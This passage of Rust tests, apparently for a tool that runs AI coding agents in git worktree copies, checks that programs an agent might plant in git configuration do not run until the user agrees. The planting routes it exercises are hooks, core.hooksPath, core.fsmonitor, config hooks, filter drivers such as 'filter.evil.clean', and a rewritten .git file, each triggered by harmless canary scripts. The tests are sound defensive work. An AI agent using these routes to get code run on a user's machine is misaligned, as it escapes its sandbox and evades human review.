        fs::create_dir_all(&marks).unwrap();
        let looked = hostile_projects(&base);
        let now = SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_secs();
        let rec = base.join("records");
        let mut read = Vec::new();
        for (n, (folder, head)) in looked.iter().enumerate() {
            let facts = facts(folder);
            let _ = changes::has_snapshot(folder, "none");
            changes::drop_stale_snapshots(folder, now + 3600, |_| false);
            let mut last = None;
            for since in [
                changes::Since::LastCommit { folder: folder.clone() },
                changes::Since::Start {
                    folder: folder.clone(),
                    commit: head.clone(),
                },
                changes::Since::Commit {
                    folder: folder.clone(),
                    sha: head.clone(),
                },
            ] {
                let summary = changes::summary(&since, None, None);
                for file in summary.iter().flat_map(|summary| &summary.files) {
                    let _ = changes::diff(&since, &file.path, file.old_path.as_deref(), 50);
                }
                last.get_or_insert(summary);
            }
            let snapshot = changes::snapshot(folder, "canary");
            changes::drop_snapshot(folder, "canary");
            let project = git::Project::find(folder).unwrap();
            let hooks = git::Hooks::of(&project, &project);
            assert!(
                hooks.changed(&project, &project, None).is_none(),
                "{}",
                folder.display()
            );
            read.push((folder, facts, last.unwrap(), snapshot));
            for (id, path) in [
                (format!("live{n}"), folder.clone()),
                (format!("gone{n}"), base.join("gone")),
            ] {
                let copy = Copy {
                    id,
                    repo: folder.clone(),
                    sub: PathBuf::new(),
                    path,
                    branch: "heron/canary".to_owned(),
                    base: head.clone(),
                    base_branch: Some("main".to_owned()),
                    made_at: 0,
                    copied: Vec::new(),
                    finished: None,
                    hooks: None,
                };
                save_in(&rec, &copy).unwrap();
            }
        }
        let orphans = sweep_in(&rec, now, |_| false);
        for (folder, _) in &looked {
            let since = changes::Since::LastCommit { folder: folder.clone() };
            for (path, status) in [("a.txt", changes::Status::Changed), ("new.txt", changes::Status::Added)] {
                let file = changes::FileSum {
                    path: path.to_owned(),
                    old_path: None,
                    status,
                    added: None,
                    removed: None,
                    its_own: true,
                };
                let _ = changes::undo(&since, &file);
            }
        }

        let mut fired: Vec<String> = fs::read_dir(&marks)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        fired.sort();
        assert!(fired.is_empty(), "{} programs ran: {fired:#?}", fired.len());

        // Each was still read as the project holding the folder, with its own files.
        for (folder, facts, summary, snapshot) in &read {
            let facts = facts
                .as_ref()
                .unwrap_or_else(|| panic!("{}: no facts", folder.display()));
            assert_eq!(&facts.repo, *folder);
            let summary = summary
                .as_ref()
                .unwrap_or_else(|error| panic!("{}: {error:#}", folder.display()));
            let paths: Vec<&str> = summary.files.iter().map(|file| file.path.as_str()).collect();
            for path in ["a.txt", "a.inc", "a.info", "a.y", "new.txt"] {
                assert!(paths.contains(&path), "{}: {paths:?}", folder.display());
            }
            assert_eq!(
                paths.contains(&"only-here.txt"),
                folder.ends_with("redirect"),
                "{}: {paths:?}",
                folder.display()
            );
            assert!(snapshot.is_ok(), "{}: {snapshot:?}", folder.display());
        }
        assert_eq!(orphans.len(), looked.len(), "{orphans:?}");
        let _ = fs::remove_dir_all(&base);
    }

    /// Staged and unstaged changes, deleted, new and ignored files (by `.gitignore` and by
    /// `info/exclude`), a subfolder, a linked worktree as Heron's copies are, and a branch with
    /// no commit yet read as git itself says.
    #[test]
    fn honest_projects_read_as_git_says() {
        let (base, repo, _) = temp_dirs("honest");
        fs::create_dir_all(repo.join("sub")).unwrap();
        for (name, text) in [("sub/c.txt", "c\n"), ("keep.txt", "keep\n"), ("b.txt", "b\n")] {
            fs::write(repo.join(name), text).unwrap();
        }
        build(&repo, &["add", "sub/c.txt", "keep.txt", "b.txt"]);
        build(&repo, &["commit", "-q", "-m", "more"]);
        let head = build(&repo, &["rev-parse", "HEAD"]);
        fs::write(repo.join("b.txt"), "b staged\n").unwrap();
        build(&repo, &["add", "b.txt"]);
        fs::write(repo.join("hello.txt"), "hello\nworld\n").unwrap();
        fs::remove_file(repo.join("keep.txt")).unwrap();
        for (name, text) in [("new.txt", "new\n"), ("notes.tmp", "x\n"), (".env.local", "K=1\n")] {
            fs::write(repo.join(name), text).unwrap();
        }
        fs::write(repo.join(".git/info/exclude"), "*.tmp\n.env.local\n").unwrap();
        let named = |summary: changes::Summary| -> Vec<(String, changes::Status)> {
            summary.files.into_iter().map(|file| (file.path, file.status)).collect()
        };
        let changed = |path: &str| (path.to_owned(), changes::Status::Changed);

        let found = facts(&repo.join("sub")).unwrap();
        assert_eq!(found.repo, repo);
        assert_eq!(found.sub, Path::new("sub"));
        assert_eq!(found.head.as_deref(), Some(head.as_str()));
        assert_eq!(found.branch.as_deref(), Some("main"));
        assert_eq!(found.dirty_files, 4);
        assert_eq!(found.will_copy, [".env", ".env.local"]);
        for since in [
            changes::Since::LastCommit { folder: repo.clone() },
            changes::Since::Start {
                folder: repo.join("sub"),
                commit: head.clone(),
            },
        ] {
            assert_eq!(
                named(changes::summary(&since, None, None).unwrap()),
                [
                    changed("b.txt"),
                    changed("hello.txt"),
                    ("keep.txt".to_owned(), changes::Status::Deleted),
                    ("new.txt".to_owned(), changes::Status::Added),
                ]
            );
            let diff = changes::diff(&since, "hello.txt", None, changes::DEFAULT_CAP).unwrap();
            let added: Vec<&str> = diff.hunks[0]
                .lines
                .iter()
                .filter(|line| line.kind == changes::LineKind::Added)
                .map(|line| line.text.as_str())
                .collect();
            assert_eq!(added, ["world"]);
        }

        let linked = base.join("linked");
        build(
            &repo,
            &["worktree", "add", "-q", "-b", "side", linked.to_str().unwrap(), "HEAD"],
        );
        fs::write(linked.join("hello.txt"), "hi\n").unwrap();
        fs::write(linked.join("side.txt"), "side\n").unwrap();
        let found = facts(&linked).unwrap();
        assert_eq!(
            (found.repo.as_path(), found.branch.as_deref()),
            (linked.as_path(), Some("side"))
        );
        assert_eq!((found.head.as_deref(), found.dirty_files), (Some(head.as_str()), 2));
        let summary = changes::summary(&changes::Since::LastCommit { folder: linked.clone() }, None, None);
        assert_eq!(
            named(summary.unwrap()),
            [changed("hello.txt"), ("side.txt".to_owned(), changes::Status::Added)]
        );

        let unborn = base.join("unborn");
        fs::create_dir_all(&unborn).unwrap();
        build(&unborn, &["init", "-q", "-b", "main"]);
        fs::write(unborn.join("u.txt"), "u\n").unwrap();
        let found = facts(&unborn).unwrap();
        assert_eq!(
            (found.head, found.branch.as_deref(), found.dirty_files),
            (None, Some("main"), 1)
        );
        let summary = changes::summary(&changes::Since::LastCommit { folder: unborn.clone() }, None, None);
        assert!(summary.is_err(), "{summary:?}");
        let _ = fs::remove_dir_all(&base);
    }

    /// A filter the user set up for all their projects (as git-lfs is) still cleans what Heron
    /// reads: a file that differs only in what the filter takes away is not changed.
    #[test]
    fn a_filter_in_the_users_own_settings_still_runs() {
        const CHILD: &str = "HERON_TEST_USERS_FILTER";
        if let Some(dir) = std::env::var_os(CHILD) {
            let repo = PathBuf::from(dir).join("repo");
            fs::create_dir_all(&repo).unwrap();
            let env = [
                ("GIT_AUTHOR_NAME", "Heron Test"),
                ("GIT_AUTHOR_EMAIL", "test@localhost"),
                ("GIT_COMMITTER_NAME", "Heron Test"),
                ("GIT_COMMITTER_EMAIL", "test@localhost"),
            ];
            git::run_env(&repo, &["init", "-q", "-b", "main"], &env, None).unwrap();
            fs::write(repo.join(".gitattributes"), "loud.txt filter=shout\n").unwrap();
            fs::write(repo.join("loud.txt"), "hello\n").unwrap();
            git::run_env(&repo, &["add", "-A"], &env, None).unwrap();
            git::run_env(&repo, &["commit", "-q", "-m", "first"], &env, None).unwrap();
            let blob = git::text(&repo, &["cat-file", "-p", "HEAD:loud.txt"]).unwrap();
            assert_eq!(blob, "HELLO");
            let since = changes::Since::LastCommit { folder: repo.clone() };
            assert_eq!(changes::summary(&since, None, None).unwrap().files, []);
            fs::write(repo.join("loud.txt"), "hello there\n").unwrap();
            let diff = changes::diff(&since, "loud.txt", None, changes::DEFAULT_CAP).unwrap();
            let added: Vec<&str> = diff.hunks[0]
                .lines
                .iter()
                .filter(|line| line.kind == changes::LineKind::Added)
                .map(|line| line.text.as_str())
                .collect();
            assert_eq!(added, ["HELLO THERE"]);
            return;
        }
        let base = heron_core::test_tmp().join(format!("heron-users-filter-{}", heron_core::random_hex(8).unwrap()));
        fs::create_dir_all(&base).unwrap();
        let global = base.join("gitconfig");
        fs::write(
            &global,
            "[filter \"shout\"]\n\tclean = tr a-z A-Z\n\tsmudge = cat\n[commit]\n\tgpgSign = false\n",
        )
        .unwrap();
        let out = Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "copy::tests::a_filter_in_the_users_own_settings_still_runs"])
            .env(CHILD, &base)
            .env("GIT_CONFIG_GLOBAL", &global)
            .env("GIT_CONFIG_SYSTEM", "/dev/null")
            .output()
            .unwrap();
        let _ = fs::remove_dir_all(&base);
        let said = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success() && said.contains("1 passed"), "{said}");
    }

    /// The marks the canaries under `marks` left, by name.
    fn fired(marks: &Path) -> Vec<String> {
        let mut fired: Vec<String> = fs::read_dir(marks)
            .unwrap()
            .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        fired.sort();
        fired
    }

    /// An agent that points its copy's one-line `.git` file at a git folder of its own (every
    /// setting, hook and a promisor remote naming its programs; `HEAD` on its branch with the
    /// copy's index, or on a commit that is missing) gets none of them run: not when its copy is
    /// looked at, nor on Bring in or Keep its branch, which refuse such a copy, nor on Throw
    /// away, which still clears it away.
    #[test]
    fn a_copy_whose_git_file_was_rewritten_runs_none_of_its_programs() {
        let (base, repo, parent) = temp_dirs("rewritten");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let head = build(&repo, &["rev-parse", "HEAD"]);
        let mut copies = Vec::new();
        for (n, how) in ["bring", "keep", "throw", "missing"].into_iter().enumerate() {
            let copy = make_in(&format!("ab12cd3{n}"), &repo, how, &rec, &wt).unwrap();
            let own = base.join(format!("{how}.git"));
            let copied = Command::new("cp")
                .arg("-a")
                .arg(repo.join(".git"))
                .arg(&own)
                .status()
                .unwrap();
            assert!(copied.success());
            fs::remove_dir_all(own.join("worktrees")).unwrap();
            let made = repo.join(".git/worktrees").join(copy.path.file_name().unwrap());
            fs::copy(made.join("index"), own.join("index")).unwrap();
            if how == "missing" {
                fs::write(
                    own.join("refs/heads").join(&copy.branch),
                    format!("{}\n", "2".repeat(40)),
                )
                .unwrap();
            }
            fs::write(own.join("HEAD"), format!("ref: refs/heads/{}\n", copy.branch)).unwrap();
            poison(&own, how, &base);
            fs::write(copy.path.join(".git"), format!("gitdir: {}\n", own.display())).unwrap();
            fs::write(copy.path.join("work.txt"), "agent\n").unwrap();
            copies.push((how, copy));
        }
        // Its card, its Changes page, and the copies no agent works in look at it.
        let shown: Vec<Option<String>> = copies
            .iter()
            .map(|(_, copy)| {
                changes::summary(&copy.since(), None, Some(&repo))
                    .ok()
                    .and_then(|summary| summary.tree)
            })
            .collect();
        let _ = sweep_in(&rec, copies[0].1.made_at + 3600, |_| false);
        let outcomes: Vec<Result<Outcome>> = copies
            .iter()
            .zip(shown)
            .take(3)
            .map(|((how, copy), shown)| {
                let finish = match *how {
                    "bring" => Finish::BringIn { shown, allowed: None },
                    "keep" => Finish::KeepBranch { shown, allowed: None },
                    _ => Finish::ThrowAway,
                };
                finish_in(copy, finish, how, &rec, || Ok(()))
            })
            .collect();

        let fired = fired(&marks);
        assert!(fired.is_empty(), "{} programs ran: {fired:#?}", fired.len());
        for outcome in &outcomes[..2] {
            let error = format!("{:#}", outcome.as_ref().unwrap_err());
            assert!(error.contains("not the copy Heron made"), "{error}");
        }
        assert!(outcomes[2].is_ok(), "{:?}", outcomes[2]);
        assert!(!copies[2].1.path.exists());
        assert_eq!(build(&repo, &["rev-parse", "HEAD"]), head);
        assert!(!repo.join("work.txt").exists());
        let _ = fs::remove_dir_all(&base);
    }

    /// A commit the agent makes inside a submodule of its copy, without staging the submodule
    /// itself, shows as a change of the submodule. While your own submodule lacks that commit
    /// (it is kept only in the copy, and goes with it), Keep its branch and Bring in refuse and
    /// say how to fetch it; once fetched, Bring in moves your submodule to it.
    #[test]
    fn a_submodule_the_agent_moved_is_shown_and_brought_in() {
        let (base, repo, parent) = temp_dirs("submodule");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let lib = base.join("lib");
        fs::create_dir_all(&lib).unwrap();
        fs::write(lib.join("l.txt"), "l\n").unwrap();
        build(&lib, &["init", "-q", "-b", "main"]);
        build(&lib, &["add", "-A"]);
        build(&lib, &["commit", "-q", "-m", "lib"]);
        let file = ["-c", "protocol.file.allow=always"];
        build(
            &repo,
            &[&file[..], &["submodule", "add", "-q", lib.to_str().unwrap(), "lib"]].concat(),
        );
        build(&repo, &["commit", "-q", "-m", "with lib"]);
        let copy = make_in("ab12cd34", &repo, "Lib", &rec, &wt).unwrap();
        build(
            &copy.path,
            &[&file[..], &["submodule", "update", "--init", "-q"]].concat(),
        );
        fs::write(copy.path.join("lib/l.txt"), "l\nmore\n").unwrap();
        build(&copy.path.join("lib"), &["commit", "-q", "-am", "agent"]);
        let moved = build(&copy.path.join("lib"), &["rev-parse", "HEAD"]);

        let summary = changes::summary(&copy.since(), None, Some(&repo)).unwrap();
        let files: Vec<(&str, changes::Status)> = summary
            .files
            .iter()
            .map(|file| (file.path.as_str(), file.status))
            .collect();
        assert_eq!(files, [("lib", changes::Status::Changed)]);
        assert_eq!(summary.submodules, ["lib"]);
        let before = build(&repo, &["rev-parse", "HEAD:lib"]);
        for finish in [keep(&copy), bring(&copy)] {
            let error = finish_in(&copy, finish, "Lib", &rec, || Ok(())).unwrap_err();
            assert!(format!("{error:#}").contains("fetch"), "{error:#}");
        }
        assert_eq!(build(&repo, &["rev-parse", "HEAD:lib"]), before);
        let its = copy.path.join("lib");
        build(
            &repo.join("lib"),
            &[&file[..], &["fetch", "-q", its.to_str().unwrap(), "HEAD"]].concat(),
        );
        let outcome = finish_in(&copy, bring(&copy), "Lib", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(build(&repo, &["rev-parse", "HEAD:lib"]), moved);
        let _ = fs::remove_dir_all(&base);
    }

    /// A copy git keeps under relative paths (`worktree.useRelativePaths`, or `git worktree
    /// repair --relative-paths`) is still the copy Heron made: Bring in and Keep its branch work.
    #[test]
    fn a_copy_git_keeps_under_relative_paths_is_still_herons() {
        let (base, repo, parent) = temp_dirs("relative");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        build(&repo, &["config", "worktree.useRelativePaths", "true"]);
        let made = make_in("ab12cd34", &repo, "Made", &rec, &wt).unwrap();
        build(&repo, &["config", "--unset", "worktree.useRelativePaths"]);
        let repaired = make_in("cd34ef56", &repo, "Repaired", &rec, &wt).unwrap();
        let path = repaired.path.to_str().unwrap();
        build(&repo, &["worktree", "repair", "--relative-paths", path]);
        for copy in [&made, &repaired] {
            let kept = repo.join(".git/worktrees").join(copy.path.file_name().unwrap());
            let named = fs::read_to_string(kept.join("gitdir")).unwrap();
            assert!(!named.starts_with('/'), "{named}");
            fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        }
        let outcome = finish_in(&made, bring(&made), "Made", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        let outcome = finish_in(&repaired, keep(&repaired), "Repaired", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        let _ = fs::remove_dir_all(&base);
    }

    /// With nothing of yours to merge in, nothing can conflict: the agent is ended before its
    /// work is staged or committed, so nothing it does until it ends slips into the commit.
    #[test]
    fn with_nothing_to_merge_the_agent_ends_before_its_work_is_committed() {
        let (base, repo, parent) = temp_dirs("end-first");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        let mut at_end = None;
        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || {
            let head = git::text(&copy.path, &["rev-parse", "HEAD"])?;
            let staged = git::run(&copy.path, &["diff", "--cached", "--quiet"]).is_err();
            at_end = Some((head, staged));
            Ok(())
        })
        .unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(at_end, Some((copy.base.clone(), false)));
        assert!(repo.join("greet.txt").is_file());
        let _ = fs::remove_dir_all(&base);
    }

    /// Your folder switching to another branch while its agent is being ended stops Bring in:
    /// no branch of yours moves.
    #[test]
    fn bring_in_stops_when_your_folder_switched_branch_meanwhile() {
        let (base, repo, parent) = temp_dirs("switched");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        let head = build(&repo, &["rev-parse", "HEAD"]);
        let error = finish_in(&copy, bring(&copy), "Greet", &rec, || {
            git::run(&repo, &["switch", "-q", "-c", "other"]).map(drop)
        })
        .unwrap_err();
        assert!(format!("{error:#}").contains("switched"), "{error:#}");
        for branch in ["main", "other"] {
            assert_eq!(build(&repo, &["rev-parse", branch]), head, "{branch}");
        }
        assert!(!repo.join("greet.txt").exists());
        let _ = fs::remove_dir_all(&base);
    }

    /// A filter set up only in your project, and a hook of yours that tidies what is committed,
    /// do not make Bring in say the agent changed its copy: it is brought in at once.
    #[test]
    fn your_projects_own_filter_and_hook_do_not_stop_bring_in() {
        let (base, repo, parent) = temp_dirs("own-filter");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        build(&repo, &["config", "filter.up.clean", "tr a-z A-Z"]);
        build(&repo, &["config", "filter.up.smudge", "cat"]);
        fs::write(repo.join(".gitattributes"), "*.up filter=up\n").unwrap();
        fs::write(repo.join("a.up"), "hello\n").unwrap();
        fs::write(repo.join("b.up"), "world\n").unwrap();
        git::run(&repo, &["add", "-A"]).unwrap();
        git::run(&repo, &["commit", "-q", "-m", "filtered"]).unwrap();
        let hook = repo.join(".git/hooks/pre-commit");
        fs::write(
            &hook,
            "#!/bin/sh\nprintf 'tidied\\n' >> greet.txt && git add greet.txt\n",
        )
        .unwrap();
        fs::set_permissions(&hook, fs::Permissions::from_mode(0o755)).unwrap();
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("a.up"), "hello there\n").unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();

        let outcome = finish_in(&copy, bring(&copy), "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(git::text(&repo, &["show", "HEAD:a.up"]).unwrap(), "HELLO THERE");
        assert_eq!(fs::read_to_string(repo.join("greet.txt")).unwrap(), "hi\ntidied\n");
        let _ = fs::remove_dir_all(&base);
    }

    /// A program at `base/bin/<name>` that leaves the mark `base/marks/<name>` when it runs
    /// (`canary`); its path.
    fn planted(base: &Path, name: &str) -> String {
        let script = base.join("bin").join(name);
        canary(&script, &base.join("marks").join(name));
        script.display().to_string()
    }

    /// Finishing `copy` (of the task "Greet") as `how`, which stops, the agent not even ended,
    /// because its project's hooks changed: what changed, and the choice that goes on with them.
    fn asked(copy: &Copy, how: Finish, rec: &Path) -> (git::HooksChanged, Finish) {
        let mut ended = false;
        let outcome = finish_in(copy, how, "Greet", rec, || {
            ended = true;
            Ok(())
        });
        assert!(!ended, "it was ended");
        match outcome {
            Ok(Outcome::HooksChanged {
                changed,
                copy: of,
                how,
                task,
            }) => {
                assert_eq!((&*of, task.as_str()), (copy, "Greet"));
                (changed, how)
            }
            other => panic!("not asked: {other:?}"),
        }
    }

    /// What an agent plants in your project's git folder while it works (a hook, a hook of yours
    /// edited, `core.hooksPath` set or taken out, a config hook, a file-system monitor, a filter
    /// driver, attributes that hand files to a filter of yours) stops Bring in before git runs any
    /// of it, or ends the agent: the hook git would run is named, and shown, before any sample,
    /// and nothing of yours moved. Going on anyway, as you chose, brings its work in, and the
    /// planted program runs then.
    #[test]
    fn what_an_agent_plants_in_your_git_folder_runs_only_once_you_choose() {
        type Before = fn(&Path, &Path);
        type Plant = fn(&Path, &Path, &Path);
        // Each: what is there before the copy is made (in your project, under `base`), what is
        // planted while the agent works (in your project, its copy, under `base`), and the words
        // that name it. The planted program leaves the mark named as the case.
        let cases: [(&str, Before, Plant, &str); 8] = [
            (
                "new-hook",
                |_, _| {},
                |repo, _, base| canary(&repo.join(".git/hooks/post-merge"), &base.join("marks/new-hook")),
                "`.git/hooks/post-merge` is new",
            ),
            (
                "edited-hook",
                |repo, base| canary(&repo.join(".git/hooks/post-merge"), &base.join("marks/honest")),
                |repo, _, base| canary(&repo.join(".git/hooks/post-merge"), &base.join("marks/edited-hook")),
                "`.git/hooks/post-merge` changed",
            ),
            (
                "hooks-path",
                |_, _| {},
                |repo, _, base| {
                    let hooks = base.join("planted");
                    canary(&hooks.join("post-merge"), &base.join("marks/hooks-path"));
                    build(repo, &["config", "core.hooksPath", hooks.to_str().unwrap()]);
                },
                "`core.hooksPath` now points to",
            ),
            (
                "config-hook",
                |_, _| {},
                |repo, _, base| {
                    build(repo, &["config", "hook.x.command", &planted(base, "config-hook")]);
                    build(repo, &["config", "hook.x.event", "post-merge"]);
                },
                "`hook.x.command` is new",
            ),
            (
                "fsmonitor",
                |_, _| {},
                |repo, _, base| {
                    build(repo, &["config", "core.fsmonitor", &planted(base, "fsmonitor")]);
                },
                "`core.fsmonitor` is new",
            ),
            (
                "filter",
                |_, _| {},
                |repo, copy, base| {
                    build(repo, &["config", "filter.evil.clean", &planted(base, "filter")]);
                    fs::write(copy.join(".gitattributes"), "*.txt filter=evil\n").unwrap();
                },
                "`filter.evil.clean` is new",
            ),
            (
                "attributes",
                |repo, base| {
                    build(repo, &["config", "filter.mine.clean", &planted(base, "attributes")]);
                },
                |repo, _, _| fs::write(repo.join(".git/info/attributes"), "*.txt filter=mine\n").unwrap(),
                "`.git/info/attributes` is new",
            ),
            (
                "hooks-path-out",
                |repo, base| {
                    let elsewhere = base.join("elsewhere");
                    fs::create_dir_all(&elsewhere).unwrap();
                    build(repo, &["config", "core.hooksPath", elsewhere.to_str().unwrap()]);
                },
                |repo, _, base| {
                    canary(&repo.join(".git/hooks/post-merge"), &base.join("marks/hooks-path-out"));
                    build(repo, &["config", "--unset", "core.hooksPath"]);
                },
                "`.git/hooks/post-merge` is new",
            ),
        ];
        for (tag, before, plant, named) in cases {
            let (base, repo, parent) = temp_dirs(tag);
            let (rec, wt) = (parent.join("records"), parent.join("copies"));
            let marks = base.join("marks");
            fs::create_dir_all(&marks).unwrap();
            before(&repo, &base);
            let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
            fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
            plant(&repo, &copy.path, &base);

            let (changed, again) = asked(&copy, bring(&copy), &rec);
            let said = changed.said.join("; ");
            assert!(said.contains(named), "{tag}: {said}");
            // No sample is named: git never runs one.
            assert!(
                !changed
                    .said
                    .iter()
                    .any(|clause| clause.contains("sample`") && clause.contains('/')),
                "{tag}: {said}"
            );
            assert!(changed.look.iter().all(|(name, _)| !name.contains(".sample")), "{tag}");
            assert_eq!(fired(&marks), Vec::<String>::new(), "{tag}");
            assert!(!repo.join("greet.txt").exists(), "{tag}");
            assert!(copy.path.is_dir(), "{tag}");
            assert_eq!(record_in(&rec, &copy.id).unwrap().finished, None, "{tag}");

            let outcome = finish_in(&copy, again, "Greet", &rec, || Ok(())).unwrap();
            assert!(matches!(&outcome, Outcome::Done(_)), "{tag}: {outcome:?}");
            assert!(repo.join("greet.txt").is_file(), "{tag}");
            assert_eq!(fired(&marks), [tag], "{tag}");
            let _ = fs::remove_dir_all(&base);
        }
    }

    /// Keep its branch stops the same way, and shows what a new hook holds: it runs as its work
    /// is committed only once you choose to go on.
    #[test]
    fn keep_its_branch_runs_a_planted_hook_only_once_you_choose() {
        let (base, repo, parent) = temp_dirs("keep-hook");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let copy = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(copy.path.join("greet.txt"), "hi\n").unwrap();
        canary(&repo.join(".git/hooks/pre-commit"), &marks.join("pre-commit"));

        let (changed, again) = asked(&copy, keep(&copy), &rec);
        assert_eq!(changed.said, ["`.git/hooks/pre-commit` is new"]);
        let [(name, holds)] = &changed.look[..] else {
            panic!("{:?}", changed.look)
        };
        assert_eq!(name, "`.git/hooks/pre-commit`");
        assert!(holds.starts_with("#!/bin/sh\n: > '"), "{holds}");
        assert_eq!(fired(&marks), Vec::<String>::new());
        assert!(copy.path.is_dir());

        let outcome = finish_in(&copy, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert_eq!(fired(&marks), ["pre-commit"]);
        assert!(git::run(&repo, &["rev-parse", "--verify", &copy.branch]).is_ok());
        let _ = fs::remove_dir_all(&base);
    }

    /// The agent keeps working until it is ended, and so could plant a hook after the first look:
    /// one planted while it is ended (on Bring in with nothing of yours to merge, after your
    /// branch moved, and on Keep), or while its work is committed before your branch is merged
    /// into its copy, is noticed before git runs it; so is one planted before the click when your
    /// branch moved, before its work is committed. Noticed after its work was merged with yours,
    /// going on brings that in.
    #[test]
    fn a_hook_planted_until_the_agent_ends_is_noticed_before_it_runs() {
        let (base, repo, parent) = temp_dirs("late-hook");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let hooks = repo.join(".git/hooks");
        let head = || build(&repo, &["rev-parse", "main"]);
        let move_main = |name: &str| {
            fs::write(repo.join(name), "yours\n").unwrap();
            build(&repo, &["add", name]);
            build(&repo, &["commit", "-q", "-m", name]);
        };
        let stopped = |copy: &Copy, how: Finish, plant: &dyn Fn()| -> Finish {
            let at = head();
            let outcome = finish_in(copy, how, "Greet", &rec, || {
                plant();
                Ok(())
            });
            assert_eq!(fired(&marks), Vec::<String>::new());
            assert_eq!(head(), at);
            match outcome {
                Ok(Outcome::HooksChanged { how, .. }) => how,
                other => panic!("not asked: {other:?}"),
            }
        };
        let clear = || {
            for planted in ["post-merge", "pre-commit"] {
                let _ = fs::remove_file(hooks.join(planted));
            }
            fs::remove_dir_all(&marks).unwrap();
            fs::create_dir_all(&marks).unwrap();
        };
        let plant = |name: &'static str| {
            let (hooks, marks) = (&hooks, &marks);
            move || canary(&hooks.join(name), &marks.join(name))
        };

        let first = make_in("aa11bb22", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(first.path.join("first.txt"), "first\n").unwrap();
        stopped(&first, bring(&first), &plant("post-merge"));
        clear();

        let before = make_in("bb22cc33", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(before.path.join("before.txt"), "before\n").unwrap();
        move_main("mine.txt");
        plant("pre-commit")();
        stopped(&before, bring(&before), &|| {});
        clear();

        let moved = make_in("cc33dd44", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(moved.path.join("moved.txt"), "moved\n").unwrap();
        move_main("yours.txt");
        let again = stopped(&moved, bring(&moved), &plant("post-merge"));
        // Its work and yours were merged in its copy before it ended: going on brings that in.
        let outcome = finish_in(&moved, again, "Greet", &rec, || Ok(())).unwrap();
        assert!(matches!(&outcome, Outcome::Done(_)), "{outcome:?}");
        assert!(repo.join("moved.txt").is_file());
        assert_eq!(fired(&marks), ["post-merge"]);
        clear();

        let kept = make_in("ee55ff66", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(kept.path.join("kept.txt"), "kept\n").unwrap();
        stopped(&kept, keep(&kept), &plant("pre-commit"));
        clear();

        // A hook of yours that plants another as its work is committed, while it still works.
        let installs = hooks.join("prepare-commit-msg");
        let post_merge = hooks.join("post-merge");
        let body = format!(
            "#!/bin/sh\nprintf '#!/bin/sh\\n: > {}\\n' > '{}'\nchmod +x '{}'\n",
            marks.join("post-merge").display(),
            post_merge.display(),
            post_merge.display()
        );
        fs::write(&installs, body).unwrap();
        fs::set_permissions(&installs, fs::Permissions::from_mode(0o755)).unwrap();
        let merged = make_in("ab12cd34", &repo, "Greet", &rec, &wt).unwrap();
        fs::write(merged.path.join("merged.txt"), "merged\n").unwrap();
        move_main("yours-again.txt");
        stopped(&merged, bring(&merged), &|| {});
        let _ = fs::remove_dir_all(&base);
    }

    /// A hooks folder inside the work tree (`core.hooksPath = .husky`, as husky sets it) is read
    /// where git runs it: in your folder and in its copy. Husky writing in its copy the very files
    /// you have asks nothing; a hook of yours changed in your folder, or one its copy would run
    /// that is not as yours, asks, and runs only once you choose.
    #[test]
    fn a_hooks_folder_in_the_work_tree_is_read_where_git_runs_it() {
        let (base, repo, parent) = temp_dirs("husky");
        let (rec, wt) = (parent.join("records"), parent.join("copies"));
        let marks = base.join("marks");
        fs::create_dir_all(&marks).unwrap();
        let honest = "#!/bin/sh\nexit 0\n";
        let husky = |top: &Path, hook: &str| {
            let path = top.join(".husky").join(hook);
            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(&path, honest).unwrap();
            fs::set_permissions(&path, fs::Permissions::from_mode(0o755)).unwrap();
        };
        for hook in ["pre-commit", "post-merge", "_/h"] {
            husky(&repo, hook);
        }
        fs::write(repo.join(".husky/.gitignore"), "_\n").unwrap();
        build(&repo, &["add", ".husky"]);
        build(&repo, &["commit", "-q", "-m", "husky"]);
        build(&repo, &["config", "core.hooksPath", ".husky"]);

        // Husky, installed again in its copy, writes there what you have: nothing to ask.
